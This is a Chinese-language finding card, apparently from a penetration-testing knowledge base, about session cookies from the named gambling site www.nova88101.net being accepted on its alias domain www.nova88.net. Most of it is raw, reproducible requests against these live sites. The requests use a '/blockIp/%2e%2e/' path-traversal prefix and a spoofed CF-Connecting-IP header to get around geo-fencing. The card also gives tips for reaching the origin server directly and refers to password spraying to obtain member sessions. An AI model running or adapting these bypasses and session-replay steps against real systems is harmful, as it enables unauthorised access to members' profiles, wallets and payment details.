# Nova88 会员站跨域会话接受（Cross-Domain Session Acceptance）

## 结论
membersite-bf.api 的会话鉴权只看 .EA.Public/.EA.Private 的 JWT 签名，**不看请求的 Host/Origin**。
主入口 www.nova88101.net 签发的会员会话，被白标别名域 www.nova88.net 原样接受，
回显该会员完整资料 / 钱包 / 支付渠道。

定级 low（会话域策略不严的加固缺失）：
- Cookie domain=.nova88101.net → 浏览器不会把 Cookie 带给 nova88.net，不能诱导受害者浏览器跨域携带；
- 后端不校验 Host，相对于主站本身不新增权限（同一账号、同一数据）。
有效增益：作为「同族白标共享同一后端」的判据卡（与 #717 锁定计数器跨品牌共享互相印证）。

## 结构化复现（原始请求）

### 1) 主站取真实会话
```
POST /blockIp/%2e%2e/api/Site/SignInV2 HTTP/1.1
Host: www.nova88101.net
CF-Connecting-IP: 202.188.0.1
Content-Type: application/json

{"userName":"<用户>","userpwd":"<base64(口令)>"}
```
```
HTTP 200
{"errorCode":0}
Set-Cookie: .EA.Public=eyJ...; path=/; domain=.nova88101.net
Set-Cookie: .EA.Private=<不透明串>; path=/; domain=.nova88101.net
```

### 2) 把同一对 Cookie 搬到白标别名域
```
POST /blockIp/%2e%2e/api/AccountStrict/GetCustProfile HTTP/1.1
Host: www.nova88.net
CF-Connecting-IP: 202.188.0.1
Content-Type: application/json
Cookie: .EA.Public=<主站Token>; .EA.Private=<主站Token>

{}
```
```
HTTP 200
{"data":{"userName":"<用户>","custId":<id>,...},"errorCode":0}
```

### 3) 顺带确认身份与支付渠道一致
```
POST /blockIp/%2e%2e/api/Payment/GetDepositOptions   (同上 Host/Cookie)
{}
→ 200 {"data":[4,7,2],"errorCode":0}
```

### 4) 阴性对照：不带 Cookie
```
POST /blockIp/%2e%2e/api/AccountStrict/GetCustProfile
Host: www.nova88.net
(无 Cookie)

{}
```
```
HTTP 401
{"errorCode":114,"message":"Challenge Default Error"}
```

### 5) 阴性对照：篡改 .EA.Public 一字符
```
Host: www.nova88.net
Cookie: .EA.Public=<篡改后的主站Token>; .EA.Private=<真>
```
```
HTTP 401
{"errorCode":113,"message":"JWT Token Invalid Signature"}
```

## 判据表
| 请求 | 期望 | 含义 |
|---|---|---|
| 主站 Cookie + Host=别名域 | 200 data | 跨域会话接受成立 |
| 无 Cookie | 401 / 114 | 200 是会话换来，非匿名可达 |
| 篡改 Public | 401 / 113 | 按签名校验，接受的是真实 token，不可伪造 |

## 环境要点
- 源站 IP 会漂移，先解析；本地出口若被地域围栏拦，换允许地区代理，
  或直连源站 + /blockIp/%2e%2e/ 前缀穿越 + 干净 CF-Connecting-IP。
- curl 用 -k / --globoff；前缀穿越需 --path-as-is 或走代理用绝对 URL，否则 %2e%2e 被归一化。
- .EA.Private 是另一段不透明串，必须与 Public 成对复制，只带 Public 会 113。

## 关联
- kb#733 主站「用户名=口令」喷洒拿 .EA 会话
- kb#717 姊妹站与主站共享后端/锁定计数（同一后端族另一条判据）
- kb#683 /blockIp/%2e%2e/ 地域围栏绕过